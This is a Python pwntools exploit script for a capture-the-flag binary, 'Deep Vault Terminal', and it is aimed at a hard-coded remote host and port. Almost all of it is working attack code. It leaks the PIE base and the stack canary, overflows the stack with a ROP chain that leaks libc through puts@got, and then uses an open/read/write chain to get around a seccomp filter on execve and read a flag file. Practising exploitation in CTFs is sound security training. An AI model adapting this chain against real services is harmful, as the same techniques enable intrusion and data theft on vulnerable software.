#!/usr/bin/env python3
"""PWN#002 "Deep Vault Terminal" -- remote exploit (169.58.126.107:5001).

Same bug as PWN#001 but PIE + seccomp:
  * main() prints "Vault seal: %016lx" = pie + 0x13a6  -> PIE base leak.
  * state machine reads 0x49 bytes into a 0x48 buffer, puts() it (canary leak),
    then reads 0x100 bytes (stack overflow).
  * seccomp kills only execve/execveat, so use ORW (open/read/write).

Binary gadget for rdi (no pop rdi in binary):
  pop rax ; ret        0x11e0
  pop rcx ; ret        0x1210
  pext rdi, rax, rcx ; ret   0x1529   (rcx = -1  =>  rdi = rax)

Stage 1: leak puts@got -> libc base -> return to main loop.
Stage 2: libc ORW: open(pie+0x4070="/flag/flag.txt"); read(fd,buf,0x100); write.
"""
import argparse
import re
import sys
import time
from pathlib import Path

from pwn import context, log, p64, process, remote, u64

context.log_level = "error"

HERE = Path(__file__).resolve().parent

# ---- binary offsets (PIE) ----
SEAL_OFF   = 0x13a6
PUTS_PLT   = 0x1030
PUTS_GOT   = 0x3f88
POP_RAX    = 0x11e0
POP_RCX    = 0x1210
PEXT_RDI   = 0x1529          # pext rdi, rax, rcx ; ret
MAIN_LOOP  = 0x148a          # call state_machine; jmp $
FLAG_PATH  = 0x4070          # decrypted "/flag/flag.txt"
BUF        = 0x4100          # last RW page (file-backed here, but mmap RW -> writable)

# ---- provided libc (same build as PWN#001) ----
LIBC_PUTS  = 0x82060
LIBC_OPEN  = 0x106b10
LIBC_READ  = 0x1072b0
LIBC_WRITE = 0x107d10
L_POP_RDI  = 0x2a9b7
L_POP_RSI  = 0x29e29
L_POP_RDX  = 0x96372
L_RET      = 0x2846b


def start(args):
    if args.local:
        return process([args.ld, "--library-path", args.libdir, args.exe])
    return remote(args.host, args.port, timeout=6)


def read_seal(io, timeout=4):
    io.recvuntil(b"Vault seal: ", timeout=timeout)
    line = io.recvline(timeout=timeout).strip()
    seal = int(line, 16)
    return seal


def leak_canary(io, timeout=4):
    io.recvuntil(b"Enter your name: ", timeout=timeout)
    io.send(b"A" * 72 + b"\x41")
    io.recvuntil(b"Hello, ", timeout=timeout)
    d = io.recvline(timeout=timeout)
    if len(d) < 86:
        raise ValueError(f"short leak len={len(d)}")
    canary = b"\x00" + d[73:80]
    M = u64(d[80:86].ljust(8, b"\x00"))
    return canary, M


def exploit_once(args):
    io = start(args)
    try:
        seal = read_seal(io)
        pie = seal - SEAL_OFF
        if pie % 0x1000:
            raise ValueError(f"pie not aligned: {pie:#x}")
        log.info(f"seal={seal:#x} pie={pie:#x}")

        canary, M = leak_canary(io)
        log.info(f"canary={canary.hex()} main_rbp={M:#x}")

        # stage 1: puts(puts@got) then back to main loop
        io.recvuntil(b"Leave a message for the vault keeper: ", timeout=4)
        chain1 = b"".join([
            p64(pie + POP_RAX), p64(pie + PUTS_GOT),
            p64(pie + POP_RCX), p64(0xffffffffffffffff),
            p64(pie + PEXT_RDI),
            p64(pie + PUTS_PLT),
            p64(pie + MAIN_LOOP),
        ])
        io.send(b"B" * 72 + canary + p64(M) + chain1)
        io.recvuntil(b"Message received.\n", timeout=4)
        raw = io.recv(6, timeout=4)
        if len(raw) < 6:
            raise ValueError(f"short libc leak {raw!r}")
        puts = u64(raw.ljust(8, b"\x00"))
        libc = puts - LIBC_PUTS
        if libc % 0x1000:
            raise ValueError(f"libc not aligned: {libc:#x}")
        log.info(f"puts={puts:#x} libc={libc:#x}")

        # stage 2: ORW (capture open()'s fd via pext rdi,rax,rcx with rcx=-1)
        canary2, M2 = leak_canary(io)
        io.recvuntil(b"Leave a message for the vault keeper: ", timeout=4)
        rdi = libc + L_POP_RDI
        rsi = libc + L_POP_RSI
        rdx = libc + L_POP_RDX
        ret = libc + L_RET
        chain2 = b"".join([
            p64(ret),
            p64(rdi), p64(pie + FLAG_PATH),
            p64(rsi), p64(0),
            p64(libc + LIBC_OPEN),
            p64(pie + POP_RCX), p64(0xffffffffffffffff),
            p64(pie + PEXT_RDI),                 # rdi = fd returned by open
            p64(rsi), p64(pie + BUF),
            p64(rdx), p64(0x100),
            p64(libc + LIBC_READ),
            p64(rdi), p64(1),
            p64(rsi), p64(pie + BUF),
            p64(rdx), p64(0x100),
            p64(libc + LIBC_WRITE),
        ])
        payload2 = b"D" * 72 + canary2 + b"E" * 8 + chain2
        if len(payload2) > 0x100:
            raise ValueError(f"stage2 too long {len(payload2)}")
        io.send(payload2)
        return io.recvrepeat(3)
    finally:
        io.close()


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--local", action="store_true")
    ap.add_argument("--host", default="169.58.126.107")
    ap.add_argument("--port", type=int, default=5001)
    ap.add_argument("--exe", default=str(HERE / "vault"))
    ap.add_argument("--ld", default=str(HERE / "ld-linux-x86-64.so.2"))
    ap.add_argument("--libdir", default=str(HERE))
    args = ap.parse_args()

    for attempt in range(1, 9):
        try:
            out = exploit_once(args)
        except Exception as e:
            log.warning(f"attempt {attempt}: {e}")
            time.sleep(0.2)
            continue
        m = re.search(rb"CTF\{[^}]*\}|MPTC\{[^}]*\}|[A-Za-z0-9_]+\{[^}]{4,}\}", out)
        if m:
            print(f"[+] FLAG: {m.group(0).decode()}")
            return 0
        log.warning(f"attempt {attempt}: no flag {out[:120]!r}")
    print("[-] exploit failed")
    return 1


if __name__ == "__main__":
    sys.exit(main())
